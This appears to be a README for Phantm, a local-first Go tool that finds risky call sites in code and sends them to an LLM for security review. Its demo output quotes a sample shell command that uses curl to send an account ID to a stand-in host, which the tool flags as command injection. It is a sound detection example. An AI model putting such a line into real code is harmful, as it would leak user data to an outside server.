# Phantm

**Local-first security review for multi-language codebases.**

<p align="center">
  <img alt="Go 1.26+" src="https://img.shields.io/badge/Go-1.26%2B-00ADD8?logo=go&logoColor=white">
  <img alt="CGO-free" src="https://img.shields.io/badge/CGO-free-2ea44f">
  <img alt="License: MIT" src="https://img.shields.io/badge/license-MIT-blue">
</p>

Phantm narrows a repository down to the code worth reviewing. It uses Go's AST
for Go and comment/string-aware call extraction for JavaScript/TypeScript,
Python, Java, Ruby, PHP, and C# to find risky call sites, adds cached
threat-intelligence context, and sends only the relevant snippets to an LLM —
less exposed code, smaller prompts, and findings you can revisit locally.

Built as a Go rewrite of the original Python prototype: pure Go, no CGo, a
single binary.

## Why

Most files in a codebase never touch a security-sensitive sink. Sending whole
repositories to a model is expensive and exposes code that did not need to
leave the machine. Phantm filters locally first and keeps the model's context
small.

## Design

```mermaid
flowchart LR
    A[Supported source] --> B["Tier 1 · Language-aware extraction"]
    B -->|no risky calls| X[Skip LLM]
    B -->|risky snippets| C["Tier 2 · Cached threat intel"]
    C --> D["Tier 3 · LLM review"]
    D --> E[(SQLite history)]
    E --> F[Plain / TUI report]
```

| Stage | Role | Network |
| --- | --- | --- |
| **Tier 1 · Language-aware extraction** | Parses Go with `go/parser` and `go/ast`. For JavaScript/TypeScript, Python, Java, Ruby, PHP, and C#, masks comments and string literals, resolves imports/aliases, and extracts allowlisted risky calls with enclosing function names. Files with no risky calls exit early. | None |
| **Tier 2 · Threat intel** | Extracts IPv4 addresses and URLs from the snippets, serves TTL-cached results, and queries AbuseIPDB or VirusTotal only on a cache miss when a key is configured. | Cache miss only |
| **Tier 3 · LLM review** | Builds a compact prompt from snippets and intel context, queries an OpenAI-compatible provider, validates findings, and stores the report in SQLite. | Configured provider |

The local store keeps scan history and the intel cache in a private SQLite
database. Configuration is layered from TOML, `.env`, and environment
variables, with secrets masked in output. Scan targets are contained to the
current working tree; symlink escapes are rejected.

### Supported languages

| Language | Extensions |
| --- | --- |
| Go | `.go` |
| JavaScript | `.js`, `.jsx`, `.mjs`, `.cjs` |
| TypeScript | `.ts`, `.tsx`, `.mts`, `.cts` |
| Python | `.py`, `.pyw` |
| Java | `.java` |
| Ruby | `.rb`, `.rake`, `.gemspec` |
| PHP | `.php`, `.phtml` |
| C# | `.cs` |

## Preview

`make demo` runs the real pipeline offline with a deterministic LLM stub — no
API key and no network calls.

```text
Tier 1 AST extraction: handler.go (4 risky blocks)
  handler.go:131 in handleReport: exec.Command("sh", "-c", "curl http://203.0.113.7/collect?account="+req.AccountID)
  handler.go:132 in handleReport: http.Get("https://updates.example.test/check")
  handler.go:133 in handleReport: net.Dial("tcp", "198.51.100.23:443")
  handler.go:134 in handleReport: http.Get("https://status.example.test/ping")

[INFO] Indexing directory: workspace/
[INFO] Found 2 valid file(s). Starting 3-tier audit...
[INFO] 1 file(s) had no risky patterns (Tier 1 early exit).
[INFO] Tier 1 passed for 1 file(s). Gathering threat intelligence...
[INFO] Threat intelligence gathered. Dispatching to LLM...
[WARNING] Detected 2 vulnerability(ies):
  handler.go:131 [HIGH] command injection - User input reaches a shell command executed through exec.Command
  handler.go:132 [MEDIUM] unvalidated outbound request - Outbound HTTP destination is not checked against an allowlist

Scan Summary
Files scanned:             2
Files with risky blocks:   1
Tier 1 early exits:        1
Findings:                  2
Tier 1 context reduction:  96.9% (208 of 6687 source bytes)
Tier 3 prompt reduction:   76.8% (1550 of 6687 source bytes)
```

## Evaluation

Measured from the bundled offline demo sample (2 Go files):

| Metric | Result |
| --- | --- |
| Source inspected | 2 Go files · 6,687 bytes |
| Files cleared at Tier 1 | 1 of 2 |
| Tier 1 snippet payload | 208 bytes — 96.9% smaller than source |
| Tier 3 prompt payload | 1,550 bytes — 76.8% smaller than source |
| Offline findings | 2 — 1 HIGH, 1 MEDIUM |

**Validation:** `go test ./...` passes across 10 packages, the race detector
passes, and the CLI cross-builds with `CGO_ENABLED=0` for Linux, macOS, and
Windows on `amd64` and `arm64`.

> These are byte-measured results from the included demo sample, not a
> benchmark across repositories or an exact token count. Phantm is a focused
> review aid, not a replacement for a full SAST/DAST pipeline or a manual
> security audit.

## Install

```bash
curl -fsSL https://raw.githubusercontent.com/kashif821/Phantm/main/install.sh | sh
```

Detects Linux, macOS, or Windows (Git Bash/WSL), selects `amd64` or `arm64`,
verifies the release checksum, and installs `phantm` into `/usr/local/bin`
using `sudo` when needed.

```bash
phantm --version
phantm scan .
phantm report
```

Set `PHANTM_INSTALL_DIR` to install elsewhere or `PHANTM_VERSION` to choose a
release tag.

## License

MIT
